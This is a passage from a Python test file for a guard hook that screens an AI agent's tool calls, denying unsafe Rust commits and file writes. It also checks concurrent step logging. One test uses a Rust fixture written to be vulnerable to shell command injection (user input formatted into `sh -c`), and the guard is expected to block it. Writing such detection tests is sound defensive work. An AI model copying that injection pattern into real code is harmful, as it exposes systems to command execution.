        # Standalone ENGRAM_BIN with no myelum anywhere returns None (cannot run `guard`)
        empty_home = self.tmp / "empty-home"
        empty_home.mkdir()
        with (
            mock.patch.dict(os.environ, {"ENGRAM_BIN": str(standalone_engram)}, clear=True),
            mock.patch.object(mod.shutil, "which", return_value=None),
            mock.patch.object(mod.pathlib.Path, "home", return_value=empty_home),
        ):
            self.assertIsNone(mod.find_myelum_bin())

    def test_hardening_subdir_git_strict_shell_injection_and_parallel_post_tool(self) -> None:
        # 1) git commit from subdirectory of strict repo resolves repo root -> deny
        strict_git = self.tmp / "strict-git"
        _init_git_repo(strict_git)
        (strict_git / ".engram").mkdir()
        (strict_git / ".engram" / "guard-strict").write_text("", encoding="utf-8")
        sub = strict_git / "crates" / "sub"
        sub.mkdir(parents=True)
        (sub / "lib.rs").write_text("pub fn ok() {}\n", encoding="utf-8")
        _git(strict_git, "add", ".")
        _git(strict_git, "commit", "-m", "init")
        (sub / "lib.rs").write_text("pub fn bad() { unsafe { core::hint::unreachable_unchecked(); } }\n", encoding="utf-8")
        _git(strict_git, "add", ".")
        out_sub = self._run_guard(
            "pre-tool",
            self._tool_payload("run_command", {"CommandLine": f'git -C "{sub}" commit -m "unsafe"'}, ws=self.ws),
        )
        self.assertEqual(out_sub.get("decision"), "deny", msg=f"out={out_sub}")
        self.assertIn("forbid_unsafe", out_sub["reason"])

        # 2) shell_command_injection is universal security -> deny even in non-strict plain repo
        inj_rs = (
            'use std::process::Command;\n'
            'pub fn run(user: &str) {\n'
            '    let _ = Command::new("sh")\n'
            '        .arg("-c")\n'
            '        .arg(format!("echo {user}"))\n'
            '        .status();\n'
            '}\n'
        )
        out_inj = self._run_guard(
            "pre-tool",
            self._tool_payload("write_file", {"Path": str(self.ws / "src" / "cmd.rs"), "Content": inj_rs}),
        )
        self.assertEqual(out_inj.get("decision"), "deny", msg=f"out={out_inj}")
        self.assertIn("shell_command_injection", out_inj["reason"])

        # 3) Parallel post-tool calls do not drop steps under flock
        from concurrent.futures import ThreadPoolExecutor

        s_par = "sess-par"

        def _worker(idx: int) -> dict[str, Any]:
            return self._run_guard(
                "post-tool",
                self._tool_payload(
                    "write_file",
                    {"Path": str(self.ws / "src" / f"p{idx}.rs"), "Content": f"pub const P{idx}: usize = {idx};\n"},
                    session=s_par,
                    event="PostToolUse",
                ),
            )

        with ThreadPoolExecutor(max_workers=10) as pool:
            results = list(pool.map(_worker, range(10)))
        self.assertEqual(results, [{}] * 10)
        state = json.loads((self.plugin_data / "guard-loop" / f"{s_par}.json").read_text(encoding="utf-8"))
        self.assertEqual(state["total_steps"], 10)
        self.assertEqual(len(state["steps"]), 10)


if __name__ == "__main__":
    unittest.main()
